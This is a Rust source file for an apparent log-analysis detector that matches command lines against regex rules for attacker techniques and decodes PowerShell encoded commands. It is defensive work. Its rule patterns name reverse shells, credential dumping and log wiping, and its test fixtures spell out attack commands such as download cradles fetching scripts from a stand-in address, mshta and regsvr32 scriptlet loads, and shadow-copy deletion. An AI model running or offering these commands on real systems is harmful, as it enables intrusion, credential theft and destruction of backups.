//! Command-line rules: what a command says on its own, whoever started it and wherever its
//! program lives. They read `processname` and `commandline` together, so they reach every
//! source that keeps a command: Security 4688 with command-line auditing, Sysmon 1, the
//! PowerShell logs and histories, the service and task events, auditd, shell histories.
//!
//! A rule is one regular expression over the command with cmd's carets taken out and its
//! white space folded. The patterns name the way a tool is used, not the tool: `vssadmin`
//! alone is nothing, `vssadmin delete shadows` is. A ScriptBlock (PowerShell 4104) is the
//! text of a script, where the names of cmdlets appear in code that only defines them, so
//! only the rules marked for scripts read it.
//!
//! `-EncodedCommand` is decoded (Base64 of UTF-16) and the decoded text is read by the same
//! rules: what they find is reported on the row, said to be inside the encoded command.

use rayon::prelude::*;
use regex::{Regex, RegexSet};
use std::sync::OnceLock;

use super::names::{self, Os};
use super::tree::{self, ProcessTree};
use super::Finding;
use crate::parsers::evtx::Event;
use crate::provenance::artifact_base;

/// Where a rule reads.
#[derive(Clone, Copy, PartialEq, Eq)]
enum On {
    /// Windows rows: `processname` and `commandline` together.
    Windows,
    /// Linux rows: `processname` and `commandline` together.
    Linux,
    /// The `commandline` of a new service (System 7045, Security 4697): its image path.
    NewService,
}

struct Rule {
    id: &'static str,
    variant: &'static str,
    score: u8,
    mitre: &'static str,
    on: On,
    /// Whether the rule also reads the text of a script (PowerShell 4104).
    script: bool,
    pattern: &'static str,
    title: &'static str,
    why: &'static str,
}

#[allow(clippy::too_many_arguments)]
const fn rule(id: &'static str, variant: &'static str, score: u8, mitre: &'static str, on: On, script: bool, pattern: &'static str, title: &'static str, why: &'static str) -> Rule {
    Rule { id, variant, score, mitre, on, script, pattern, title, why }
}

/// The rules, in the order they are tried: of two patterns of one rule (`CMD-DOWNLOAD/run`
/// before `CMD-DOWNLOAD/fetch`) the first that matches speaks for the rule.
const RULES: &[Rule] = &[
    // PowerShell
    rule(
        "CMD-PS-HIDDEN",
        "",
        50,
        "T1564.003",
        On::Windows,
        false,
        r#"(?:powershell|pwsh)(?:\.exe)?["']?\s[^|&;]*?[-/]w[indowstyle]{0,10}\s+["']?(?:hidden|1)\b"#,
        "PowerShell started with a hidden window",
        "The window is hidden so that whoever sits at the machine sees nothing. Scheduled maintenance scripts do it too: read what it runs.",
    ),
    rule(
        "CMD-DOWNLOAD",
        "run",
        90,
        "T1059.001",
        On::Windows,
        true,
        r#"(?:\biex\b|invoke-expression)[^\n]{0,400}?(?:\.download(?:string|data)\b|invoke-webrequest|\biwr\b|invoke-restmethod|\birm\b|net\.webclient)|(?:\.download(?:string|data)\b|invoke-webrequest|\biwr\b|invoke-restmethod|\birm\b)[^\n]{0,400}?\|\s*(?:iex\b|invoke-expression)"#,
        "downloads a script and runs it in memory",
        "The download cradle: the script is fetched and handed to Invoke-Expression without touching the disk. Where it downloads from is the next question.",
    ),
    rule(
        "CMD-DOWNLOAD",
        "fetch",
        65,
        "T1105",
        On::Windows,
        false,
        r#"\.download(?:string|file|data)\s*\(|start-bitstransfer\b|bitsadmin(?:\.exe)?["']?\s[^\n]*/transfer\b|certutil(?:\.exe)?["']?\s[^\n]*[-/](?:urlcache|verifyctl)\b|\b(?:invoke-webrequest|iwr)\b[^\n|]*https?://"#,
        "fetches a file from the network",
        "One line that brings a file in. Installers and update scripts do the same: the address and what runs next tell them apart.",
    ),
    // signed programs that run what they are pointed at
    rule(
        "CMD-MSHTA",
        "",
        90,
        "T1218.005",
        On::Windows,
        false,
        r#"mshta(?:\.exe)?["']?\s+["']?(?:https?://|javascript:|vbscript:|about:)"#,
        "mshta runs a script from an address or from its own command line",
        "mshta.exe is signed by Microsoft and runs the script it is given, from a URL or inline. HTML applications on disk are rare; this form is how a dropper starts.",
    ),
    rule(
        "CMD-REGSVR32",
        "",
        90,
        "T1218.010",
        On::Windows,
        false,
        r#"regsvr32(?:\.exe)?["']?\s[^\n]*(?:[/-]i:\s*["']?(?:https?://|\\\\)|[/-]i:[^\n]*scrobj\.dll|scrobj\.dll[^\n]*[/-]i:)"#,
        "regsvr32 loads a scriptlet",
        "regsvr32 with /i: and an address, or /i: and scrobj.dll, runs a script (Squiblydoo). Registering a library, scrobj.dll included, needs no /i:.",
    ),
    rule(
        "CMD-RUNDLL32",
        "",
        90,
        "T1218.011",
        On::Windows,
        false,
        r#"rundll32(?:\.exe)?["']?\s[^\n]*(?:javascript:|vbscript:|url\.dll,\s*(?:openurla?|fileprotocolhandler)\s+["']?(?:file|shell|search-ms|ms-[a-z0-9-]+):|url\.dll,\s*(?:openurla?|fileprotocolhandler)\s[^\n]*\.(?:exe|scr|com|pif|bat|cmd|ps1|vbs|vbe|js|jse|wsf|hta|lnk|url|cpl|msi)["']?\s*$|shell32\.dll,\s*shellexec_rundll|advpack\.dll,\s*(?:launchinfsection|registerocx)|zipfldr\.dll,\s*routethecall|pcwutl\.dll,\s*launchapplication)"#,
        "rundll32 used to run a script or another program",
        "These entry points make rundll32 start whatever follows them. The shell uses a few of them itself, with documents; a script or a program from a scratch folder is not that.",
    ),
    rule(
        "CMD-MSIEXEC-REMOTE",
        "",
        75,
        "T1218.007",
        On::Windows,
        false,
        r#"msiexec(?:\.exe)?["']?\s(?:[^\n]*\s)?[/-](?:i|package|a|p|update|j[um]?|f[a-z]*)\s*["']?https?://"#,
        "msiexec installs a package straight from an address",
        "The package is downloaded and run as an installer in one step. Software deployment does it from known servers.",
    ),
    rule(
        "CMD-WMIC-XSL",
        "",
        85,
        "T1220",
        On::Windows,
        false,
        r#"wmic(?:\.exe)?["']?\s[^\n]*/format:\s*["']?(?:https?://|\\\\|[a-z]:\\|[^\s"']+\.xsl)"#,
        "wmic formats its output with a stylesheet of somebody's own",
        "A stylesheet can carry script, and wmic runs it (Squiblytwo). The built-in formats are words (list, csv, table), not files or addresses.",
    ),
    rule(
        "CMD-CERTUTIL-DECODE",
        "",
        70,
        "T1140",
        On::Windows,
        false,
        r#"certutil(?:\.exe)?["']?\s[^\n]*[-/]decode(?:hex)?\b"#,
        "certutil decodes a file",
        "A file brought in as text (Base64 or hex) is turned back into what it is. Certificate work uses -decode rarely and on .cer files.",
    ),
    // impact, traces, credentials
    rule(
        "CMD-SHADOW-DELETE",
        "",
        95,
        "T1490",
        On::Windows,
        true,
        r#"vssadmin(?:\.exe)?["']?\s+(?:delete\s+shadows|resize\s+shadowstorage)|wmic(?:\.exe)?["']?\s[^\n]*shadowcopy\s+delete|wbadmin(?:\.exe)?["']?\s+delete\s+(?:catalog|systemstatebackup|backup)|bcdedit(?:\.exe)?["']?\s[^\n]*(?:recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)|win32_shadowcopy[^\n]{0,200}(?:\.delete\(|remove-wmiobject|remove-ciminstance)"#,
        "shadow copies, backups or the recovery options removed",
        "What ransomware does just before it encrypts, so that nothing can be rolled back.",
    ),
    rule(
        "CMD-LOG-CLEAR",
        "",
        90,
        "T1070.001",
        On::Windows,
        false,
        r#"wevtutil(?:\.exe)?["']?\s+(?:cl|clear-log)\s|\bclear-eventlog\b|\bremove-eventlog\b|fsutil(?:\.exe)?["']?\s+usn\s+deletejournal|auditpol(?:\.exe)?["']?\s+/(?:clear|remove)\b|auditpol(?:\.exe)?["']?\s+/set\b[^\n]*/(?:success|failure):disable"#,
        "an event log or the change journal cleared, or auditing turned off",
        "Done to hide what came before it. Administrators do it rarely, and seldom from a script.",
    ),
    rule(
        "CMD-CRED-DUMP",
        "",
        95,
        "T1003",
        On::Windows,
        true,
        r#"sekurlsa::|lsadump::|kerberos::(?:golden|ptt)|comsvcs(?:\.dll)?[, ]+#?(?:minidump|24)\b|procdump(?:64)?(?:\.exe)?["']?\s[^\n]*lsass|ntdsutil(?:\.exe)?["']?\s[^\n]*(?:\bifm\b|ac\s+i(?:nstance)?\s+ntds)|\breg(?:\.exe)?["']?\s+save\s+["']?hk(?:lm|ey_local_machine)\\(?:sam|security|system)(?:["'\s]|$)|out-minidump|invoke-mimikatz|esentutl(?:\.exe)?["']?\s[^\n]*ntds\.dit"#,
        "goes after stored credentials",
        "LSASS memory, the SAM and NTDS.dit hold the passwords of the machine or the domain. Few legitimate commands name them this way.",
    ),
    rule(
        "CMD-DEFENDER-OFF",
        "",
        85,
        "T1562.001",
        On::Windows,
        false,
        r#"set-mppreference\b[^\n]*-disable\w+[\s:]+(?:\$true|1)\b|add-mppreference\b[^\n]*-exclusion(?:path|process|extension)|(?:\bsc(?:\.exe)?["']?\s+(?:\\\\\S+\s+)?(?:stop|delete|config)|\bnet1?(?:\.exe)?["']?\s+stop)\s+(?:windefend|sense|wdnissvc)\b|netsh(?:\.exe)?["']?\s+(?:advfirewall\s+set\s+\w+\s+state\s+off|firewall\s+set\s+opmode\s+(?:mode=)?disable)"#,
        "the antivirus or the firewall turned off or given an exclusion",
        "Protection is switched off, or a folder is put out of its sight, before something is brought in. Some installers add exclusions for themselves: the folder says which.",
    ),
    // accounts and persistence
    rule(
        "CMD-ADMIN-ADD",
        "",
        80,
        "T1098",
        On::Windows,
        false,
        r#"\bnet1?(?:\.exe)?["']?\s+(?:localgroup|group)\s+["']?(?:administrators|administradores|administrateurs|administratoren|domain admins|enterprise admins|remote desktop users)["']?\s[^\n]*/add\b"#,
        "an account added to a privileged group",
        "Membership of Administrators, Domain Admins or Remote Desktop Users given from a command line. Provisioning scripts do it once, at build time.",
    ),
    rule(
        "CMD-ACCOUNT-ADD",
        "",
        60,
        "T1136.001",
        On::Windows,
        false,
        r#"\bnet1?(?:\.exe)?["']?\s+user\s[^\n]*/add\b"#,
        "a user account created from the command line",
        "net user /add is how an account is made without the console. Build scripts do it; so does an intruder who wants a way back in.",
    ),
    rule(
        "CMD-RUNKEY-ADD",
        "",
        70,
        "T1547.001",
        On::Windows,
        false,
        r#"\breg(?:\.exe)?["']?\s+add\s[^\n]*\\currentversion\\run(?:once)?\b"#,
        "a Run key written from the command line",
        "What is written there starts at every logon. Installers write Run keys through their own code, seldom through reg.exe.",
    ),
    rule(
        "CMD-SCHTASKS-CREATE",
        "shell",
        75,
        "T1053.005",
        On::Windows,
        false,
        r#"schtasks(?:\.exe)?["']?\s[^\n]*/create\b[^\n]*/tr\s+["']*[^\n]*?(?:powershell|pwsh|cmd(?:\.exe)?["']?\s*/c|mshta|wscript|cscript|rundll32|regsvr32|\\temp\\|\\appdata\\|\\users\\public\\|\\programdata\\)"#,
        "a scheduled task created to run a shell or a file in a scratch folder",
        "A task made from the command line whose action is a script host, or a program where anyone can write: persistence for something dropped, not installed.",
    ),
    rule(
        "CMD-SCHTASKS-CREATE",
        "plain",
        45,
        "T1053.005",
        On::Windows,
        false,
        r#"schtasks(?:\.exe)?["']?\s[^\n]*/create\b"#,
        "a scheduled task created from the command line",
        "schtasks /create is how a task is made without the console. Software installers do it; so does persistence.",
    ),
    rule(
        "CMD-SERVICE-CREATE",
        "shell",
        80,
        "T1543.003",
        On::Windows,
        false,
        r#"\bsc(?:\.exe)?["']?\s+(?:\\\\\S+\s+)?(?:create|config)\s[^\n]*binpath=\s*["']*[^\n]*?(?:cmd(?:\.exe)?["']?\s*/c|%comspec%|powershell|pwsh|mshta|rundll32|regsvr32|\\temp\\|\\users\\public\\|\\programdata\\)"#,
        "a service created or changed to run a shell or a file in a scratch folder",
        "A real service is a program. One whose program is a command line, or lives where anyone can write, is how PsExec-like tools and many implants install themselves.",
    ),
    rule(
        "CMD-SERVICE-CREATE",
        "plain",
        45,
        "T1543.003",
        On::Windows,
        false,
        r#"\bsc(?:\.exe)?["']?\s+(?:\\\\\S+\s+)?create\s"#,
        "a service created from the command line",
        "sc create is how a service is made by hand. Installers register theirs through the installer service.",
    ),
    rule(
        "CMD-SERVICE-COMMAND",
        "",
        85,
        "T1569.002",
        On::NewService,
        false,
        r#"^\s*["']?(?:%comspec%|(?:(?:%systemroot%|%windir%|[a-z]:\\windows)\\(?:system32|syswow64)\\)?cmd(?:\.exe)?["']?\s+/[cqk]\b|(?:[a-z]:\\windows\\system32\\windowspowershell\\v1\.0\\)?(?:powershell|pwsh)(?:\.exe)?["']?\s|(?:[a-z]:\\windows\\system32\\)?mshta(?:\.exe)?["']?\s)"#,
        "a new service whose program is a command line",
        "The image path of the service is a shell with a command. PsExec clones, Impacket's smbexec and many implants run their command this way, as SYSTEM.",
    ),
    // Linux
    rule(
        "CMD-REVERSE-SHELL",
        "",
        95,
        "T1059.004",
        On::Linux,
        true,
        r#"(?:>&|&>|<>)\s*/dev/(?:tcp|udp)/\S+|\b(?:ba|z|k|da)?sh\s+-i\b[^\n]*/dev/(?:tcp|udp)/|\bbash\s+-i\s*[>&]|\bn(?:c|cat|etcat)\b[^|;\n]*\s-[a-z]*[ec]\s*\S*(?:sh|bash)\b|\bmkfifo\b[^\n]*\bn(?:c|cat)\b|\bsocat\b[^\n]*\bexec:|pty\.spawn\(|\bphp\s+-r\s[^\n]*fsockopen|\bruby\s+-rsocket\b|\bperl\s+-e\s[^\n]*\bsocket\b"#,
        "hands a shell to the network",
        "The shapes of a reverse shell. Very few scripts have a reason to be written like this.",
    ),
    rule(
        "CMD-PIPE-TO-SHELL",
        "",
        70,
        "T1105",
        On::Linux,
        false,
        r#"\b(?:curl|wget)\b[^|;\n]*\|\s*(?:sudo\s+(?:-\w+\s+)*)?(?:ba|z|da|k)?sh\b|\b(?:ba|z|da)?sh\s+(?:-c\s+)?["']?(?:\$\(|<\()\s*(?:curl|wget)\b|\bbase64\s+(?:-d|--decode)\b[^|;\n]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\bpython[23]?\s+-c\s[^\n]*(?:b64decode|urlopen)"#,
        "downloads or decodes something and runs it at once",
        "What is fetched or decoded goes straight into a shell and never rests on disk. Install one-liners are written the same way: the address says which.",
    ),
    rule(
        "CMD-LD-PRELOAD",
        "",
        65,
        "T1574.006",
        On::Linux,
        false,
        r#"\bld_preload=\S+|/etc/ld\.so\.preload"#,
        "a library forced into other programs",
        "LD_PRELOAD and /etc/ld.so.preload load a library before every other: how a user-mode rootkit hides, and how a few tools (allocators, fakeroot) do honest work.",
    ),
    rule(
        "CMD-HISTORY-CLEAR",
        "",
        80,
        "T1070.003",
        On::Linux,
        false,
        r#"\bhistory\s+-c\b|\bunset\s+histfile\b|\bhistfile=/dev/null|\bhist(?:file)?size=0\b|\b(?:rm|shred|truncate)\b[^|;\n]*\.(?:bash|zsh)_history|\bln\s+-s\w*\s+/dev/null\s+\S*_history|\bset\s+\+o\s+history\b"#,
        "the shell history cleared or switched off",
        "Somebody does not want the commands of this session kept.",
    ),
    rule(
        "CMD-LOG-WIPE",
        "",
        85,
        "T1070.002",
        On::Linux,
        false,
        r#"\b(?:rm|shred|truncate)\b[^|;\n]*\s/var/log/(?:auth|secure|syslog|messages|wtmp|btmp|lastlog|audit)|(?:^|[^>])>\s*/var/log/(?:auth|secure|syslog|messages|wtmp|btmp|lastlog)\b|\bjournalctl\b[^\n]*--vacuum-(?:time|size)=\s*(?:1s|1k|0)\b"#,
        "a system log deleted or emptied",
        "The logs that say who logged in and what ran are removed by hand. Rotation does not go through rm.",
    ),
    rule(
        "CMD-CHATTR-IMMUTABLE",
        "",
        55,
        "T1222.002",
        On::Linux,
        false,
        r#"\bchattr\s+(?:-\w+\s+)*\+\w*i\w*\b"#,
        "a file made immutable",
        "chattr +i keeps even root from changing or deleting a file until the flag is taken off: used to protect a backdoor or a planted key. Hardening guides use it on a few system files.",
    ),
];

struct Engine {
    set: RegexSet,
    each: Vec<Regex>,
    encoded: Regex,
}

fn engine() -> &'static Engine {
    static ENGINE: OnceLock<Engine> = OnceLock::new();
    ENGINE.get_or_init(|| {
        let patterns: Vec<String> = RULES.iter().map(|r| format!("(?i){}", r.pattern)).collect();
        Engine {
            set: RegexSet::new(&patterns).expect("the patterns of the command rules are valid"),
            each: patterns.iter().map(|p| Regex::new(p).expect("the patterns of the command rules are valid")).collect(),
            // powershell ... -e / -enc / -EncodedCommand <base64>: any prefix of the parameter's name
            encoded: Regex::new(r#"(?i)(?:powershell|pwsh)(?:\.exe)?["']?\s[^|&;]*?[-/](e[a-z]{0,13})\s+["']?([a-z0-9+/]{16,}={0,2})"#).expect("valid"),
        }
    })
}

/// Runs the command-line rules over every row.
pub fn run(events: &[Event], tree: &ProcessTree) -> Vec<Finding> {
    // every row is judged on its own: the rows go to the pool and `collect` keeps their order
    (0..events.len())
        .into_par_iter()
        .flat_map_iter(|i| {
            let e = &events[i];
            if tree::is_process_exit(&e.artifact) {
                return Vec::new();
            }
            judge(&e.artifact, &e.processname, e.commandline.as_deref().unwrap_or("")).into_iter().map(|hit| mk(events, tree, i, hit)).collect()
        })
        .collect()
}

/// What a rule found on a row.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hit {
    pub rule_id: &'static str,
    pub variant: &'static str,
    pub score: u8,
    pub mitre: &'static str,
    pub title: String,
    pub explanation: String,
}

impl Hit {
    /// The key of the pattern in the rarity table: `CMD-DOWNLOAD/run`, `CMD-MSHTA`.
    pub fn key(&self) -> String {
        if self.variant.is_empty() {
            self.rule_id.to_string()
        } else {
            format!("{}/{}", self.rule_id, self.variant)
        }
    }
}

/// The rules that fire on one row, by what the row says. At most one hit a rule.
pub fn judge(artifact: &str, processname: &str, commandline: &str) -> Vec<Hit> {
    if commandline.trim().is_empty() && processname.trim().is_empty() {
        return Vec::new();
    }
    let os = names::os_of(artifact);
    let script = artifact_base(artifact) == "evtx:powershell:4104";
    let new_service = matches!(artifact_base(artifact), "evtx:7045" | "evtx:4697");
    let command = fold(commandline);
    // the program goes in front of its command unless the command already names it
    // (`C:\Windows\System32\cmd.exe` and `cmd.exe /c ...`, `curl` and `curl -fsSL ...`)
    let program = fold(processname);
    let base = program.rsplit(['\\', '/']).next().unwrap_or("").to_lowercase();
    let whole = if base.is_empty() || command.to_lowercase().contains(&base) { command.clone() } else { format!("{} {}", program, command) };
    let mut hits = Vec::new();
    scan(os, script, new_service, &whole, &command, "", &mut hits);
    if os == Os::Windows && !script {
        if let Some(found) = obfuscated(commandline) {
            push(&mut hits, "CMD-OBFUSCATED", "", 65, "T1027", format!("the command is written to be hard to read ({})", found), "Carets, character codes or strings glued together piece by piece spell a command that a filter on its text would miss. A person typing has no reason to write it so.".to_string());
        }
        if let Some((decoded, readable)) = encoded_command(&whole) {
            let (title, explanation) = if readable {
                (
                    format!("PowerShell run with an encoded command: {}", shorten(&decoded, 90)),
                    "-EncodedCommand carries the script as Base64. Management tools use it to pass quotes safely; so does nearly every dropper. The decoded script is in the title, and the rules have read it too.".to_string(),
                )
            } else {
                ("PowerShell run with an encoded command that does not decode to text".to_string(), "-EncodedCommand carries the script as Base64 of UTF-16. This one decodes to something else: cut short by the log, compressed, or not a script.".to_string())
            };
            push(&mut hits, "CMD-PS-ENCODED", "", 60, "T1027.010", title, explanation);
            if readable {
                let inner = fold(&decoded);
                scan(Os::Windows, false, false, &inner, &inner, " (inside the encoded command)", &mut hits);
            }
        }
    }
    hits
}

/// Holds the rules against a text. `whole` is the program and its command, `command` the
/// command alone (what a new service's image path is read from).
fn scan(os: Os, script: bool, new_service: bool, whole: &str, command: &str, note: &str, hits: &mut Vec<Hit>) {
    let eng = engine();
    let in_whole = eng.set.matches(whole);
    let in_command = if new_service { Some(eng.set.matches(command)) } else { None };
    for (n, r) in RULES.iter().enumerate() {
        let text = match r.on {
            On::Windows if os == Os::Windows && (r.script || !script) && in_whole.matched(n) => whole,
            On::Linux if os == Os::Linux && in_whole.matched(n) => whole,
            On::NewService if in_command.as_ref().is_some_and(|m| m.matched(n)) => command,
            _ => continue,
        };
        // the title quotes the command from where the pattern starts
        let Some(found) = eng.each[n].find(text) else { continue };
        push(hits, r.id, r.variant, r.score, r.mitre, format!("{}{}: {}", r.title, note, shorten(&text[found.start()..], 90)), r.why.to_string());
    }
}

/// One hit a rule: the first pattern that matched speaks for it.
fn push(hits: &mut Vec<Hit>, rule_id: &'static str, variant: &'static str, score: u8, mitre: &'static str, title: String, explanation: String) {
    if !hits.iter().any(|h| h.rule_id == rule_id) {
        hits.push(Hit { rule_id, variant, score, mitre, title, explanation });
    }
}

/// The command as the rules read it: cmd's carets out (`p^o^w^e^r`), white space folded.
fn fold(s: &str) -> String {
    s.replace('^', "").split_whitespace().collect::<Vec<_>>().join(" ")
}

/// A text cut to `max` characters for a title, with what would break a line escaped.
fn shorten(s: &str, max: usize) -> String {
    let clean: String = s.chars().map(|c| if c.is_control() { ' ' } else { c }).collect();
    let clean = clean.split_whitespace().collect::<Vec<_>>().join(" ");
    if clean.chars().count() <= max {
        clean
    } else {
        format!("{}...", clean.chars().take(max).collect::<String>())
    }
}

/// What makes a command hard to read on purpose, in words; `None` when nothing does.
fn obfuscated(raw: &str) -> Option<String> {
    let chars: Vec<char> = raw.chars().collect();
    let word = |c: char| c.is_ascii_alphanumeric();
    // a caret between two letters: c^m^d. One before a special character is ordinary cmd.
    let carets = (1..chars.len().saturating_sub(1)).filter(|&i| chars[i] == '^' && word(chars[i - 1]) && word(chars[i + 1])).count();
    if carets >= 4 {
        return Some(format!("{} carets inside words", carets));
    }
    let lower = raw.to_lowercase();
    let codes = lower.matches("[char]").count();
    if codes >= 4 {
        return Some(format!("{} character codes", codes));
    }
    // 'a'+'b'+'c': short pieces of a string glued together
    let glued = lower.matches("'+'").count() + lower.matches("\"+\"").count();
    if glued >= 4 {
        return Some(format!("a string glued from {} pieces", glued + 1));
    }
    // a backtick between two letters of a PowerShell word: i`e`x
    if lower.contains("powershell") || lower.contains("pwsh") {
        let ticks = (1..chars.len().saturating_sub(1)).filter(|&i| chars[i] == '`' && word(chars[i - 1]) && word(chars[i + 1])).count();
        if ticks >= 3 {
            return Some(format!("{} backticks inside words", ticks));
        }
    }
    None
}

/// What `powershell -EncodedCommand <base64>` runs, for whoever shows a command line: the
/// decoded script when the command carries one and it reads as text.
pub fn decoded(commandline: &str) -> Option<String> {
    encoded_command(&fold(commandline)).filter(|(_, reads)| *reads).map(|(text, _)| text)
}

/// The script of `powershell -EncodedCommand <base64>`: the decoded text and whether it
/// reads as text. `None` when the command carries no encoded command.
fn encoded_command(whole: &str) -> Option<(String, bool)> {
    let caps = engine().encoded.captures(whole)?;
    let name = caps.get(1)?.as_str().to_ascii_lowercase();
    // -e, -ec, -enc ... -encodedcommand: PowerShell takes any prefix; -ep and -ex are others
    if !("encodedcommand".starts_with(&name) || name == "ec") {
        return None;
    }
    let bytes = base64(caps.get(2)?.as_str())?;
    let text = if bytes.len() >= 2 && bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count() * 2 >= bytes.len() / 2 {
        let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        String::from_utf16_lossy(&units)
    } else {
        String::from_utf8_lossy(&bytes).into_owned()
    };
    let total = text.chars().count().max(1);
    let plain = text.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace() || c.is_alphabetic()).count();
    Some((text, plain * 100 >= total * 85))
}

/// Standard Base64, padding optional. `None` for a character outside the alphabet.
fn base64(s: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 4 * 3);
    let (mut acc, mut bits) = (0u32, 0u32);
    for c in s.bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' => break,
            _ => return None,
        };
        acc = (acc << 6) | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    Some(out)
}

fn mk(events: &[Event], tree: &ProcessTree, i: usize, hit: Hit) -> Finding {
    let e = &events[i];
    Finding {
        row: i,
        timestamp: e.timestamp.clone(),
        computer: e.computer.clone(),
        rule_id: hit.rule_id,
        variant: hit.variant,
        score: hit.score,
        mitre: hit.mitre,
        title: hit.title,
        explanation: hit.explanation,
        lineage: if tree::is_process_start(&e.artifact) { tree.lineage(events, i) } else { String::new() },
        pid: e.pid,
        processname: e.processname.clone(),
        commandline: e.commandline.clone().unwrap_or_default(),
        parentprocessname: e.parentprocessname.clone(),
        subject_username: e.subject_username.clone(),
        artifact: e.artifact.clone(),
        related: String::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(artifact: &str, process: &str, command: &str) -> Vec<String> {
        judge(artifact, process, command).iter().map(|h| h.key()).collect()
    }

    fn win(command: &str) -> Vec<String> {
        ids("evtx:4688", "", command)
    }

    fn linux(command: &str) -> Vec<String> {
        ids("linux:audit:execve", "", command)
    }

    /// `text` as PowerShell encodes a command: Base64 of UTF-16 LE.
    fn encode(text: &str) -> String {
        const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let b = [chunk[0], *chunk.get(1).unwrap_or(&0), *chunk.get(2).unwrap_or(&0)];
            let n = (b[0] as u32) << 16 | (b[1] as u32) << 8 | b[2] as u32;
            out.push(A[(n >> 18) as usize & 63] as char);
            out.push(A[(n >> 12) as usize & 63] as char);
            out.push(if chunk.len() > 1 { A[(n >> 6) as usize & 63] as char } else { '=' });
            out.push(if chunk.len() > 2 { A[n as usize & 63] as char } else { '=' });
        }
        out
    }

    #[test]
    fn the_patterns_compile_and_every_rule_says_what_it_is() {
        let _ = engine();
        for r in RULES {
            assert!(r.id.starts_with("CMD-"), "{}", r.id);
            assert!(r.mitre.starts_with('T'), "{}", r.id);
            assert!(!r.title.is_empty() && r.why.ends_with('.'), "{}", r.id);
            assert!(r.score <= 100, "{}", r.id);
        }
    }

    #[test]
    fn base64_of_utf16_is_decoded() {
        assert_eq!(base64("aGVsbG8=").as_deref(), Some(b"hello".as_slice()));
        assert_eq!(base64("aGVsbG8").as_deref(), Some(b"hello".as_slice()));
        assert_eq!(base64("a b"), None);
        let b64 = encode("Write-Host 'hi there'");
        let (text, readable) = encoded_command(&format!("powershell.exe -NoProfile -enc {}", b64)).unwrap();
        assert_eq!(text, "Write-Host 'hi there'");
        assert!(readable);
        // -ep (ExecutionPolicy) and -ex are not the encoded command
        assert!(encoded_command("powershell.exe -ep AAAAAAAAAAAAAAAAAAAAAAAA").is_none());
        assert!(encoded_command("notepad.exe -e AAAAAAAAAAAAAAAAAAAAAAAA").is_none());
    }

    #[test]
    fn an_encoded_command_is_decoded_and_read_by_the_rules() {
        let b64 = encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')");
        let hits = judge("evtx:4688", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", &format!("powershell.exe -nop -w hidden -EncodedCommand {}", b64));
        let keys: Vec<String> = hits.iter().map(|h| h.key()).collect();
        assert_eq!(keys, ["CMD-PS-HIDDEN", "CMD-PS-ENCODED", "CMD-DOWNLOAD/run"]);
        assert!(hits[1].title.starts_with("PowerShell run with an encoded command: IEX (New-Object Net.WebClient).DownloadString("), "{}", hits[1].title);
        assert!(hits[2].title.contains("(inside the encoded command)"), "{}", hits[2].title);
        // a harmless encoded command is the encoded rule alone
        assert_eq!(win(&format!("powershell -e {}", encode("Get-Date | Out-Null; exit 0"))), ["CMD-PS-ENCODED"]);
        assert_eq!(decoded(&format!("powershell -nop -enc {}", encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"))).as_deref(), Some("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"));
        assert_eq!(decoded("powershell -c whoami"), None);
        // Base64 that is not UTF-16 text
        let hits = judge("evtx:4688", "", "powershell -enc /////////////////////w==");
        assert_eq!(hits.len(), 1);
        assert!(hits[0].title.contains("does not decode to text"));
    }

    #[test]
    fn windows_commands() {
        let cases: &[(&str, &[&str])] = &[
            (r#"powershell -c "IEX (iwr http://198.51.100.7/x.ps1)""#, &["CMD-DOWNLOAD/run"]),
            (r"powershell (New-Object Net.WebClient).DownloadFile('http://198.51.100.7/a.exe','C:\Users\Public\a.exe')", &["CMD-DOWNLOAD/fetch"]),
            ("bitsadmin /transfer job /download /priority high http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe", &["CMD-DOWNLOAD/fetch"]),
            ("certutil.exe -urlcache -split -f http://198.51.100.7/a.exe a.exe", &["CMD-DOWNLOAD/fetch"]),
            ("certutil -decode a.txt a.exe", &["CMD-CERTUTIL-DECODE"]),
            ("mshta.exe javascript:a=GetObject(\"script:http://198.51.100.7/a.sct\").Exec();close()", &["CMD-MSHTA"]),
            ("mshta http://198.51.100.7/a.hta", &["CMD-MSHTA"]),
            ("regsvr32 /s /n /u /i:http://198.51.100.7/a.sct scrobj.dll", &["CMD-REGSVR32"]),
            ("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)", &["CMD-RUNDLL32"]),
            ("rundll32 url.dll,FileProtocolHandler C:\\Users\\Public\\a.exe", &["CMD-RUNDLL32"]),
            ("msiexec /q /i http://198.51.100.7/a.msi", &["CMD-MSIEXEC-REMOTE"]),
            ("wmic os get /format:\"http://198.51.100.7/a.xsl\"", &["CMD-WMIC-XSL"]),
            ("vssadmin.exe delete shadows /all /quiet", &["CMD-SHADOW-DELETE"]),
            ("cmd /c wmic shadowcopy delete", &["CMD-SHADOW-DELETE"]),
            ("wbadmin delete catalog -quiet", &["CMD-SHADOW-DELETE"]),
            ("bcdedit /set {default} recoveryenabled no", &["CMD-SHADOW-DELETE"]),
            ("wevtutil cl Security", &["CMD-LOG-CLEAR"]),
            ("fsutil usn deletejournal /D C:", &["CMD-LOG-CLEAR"]),
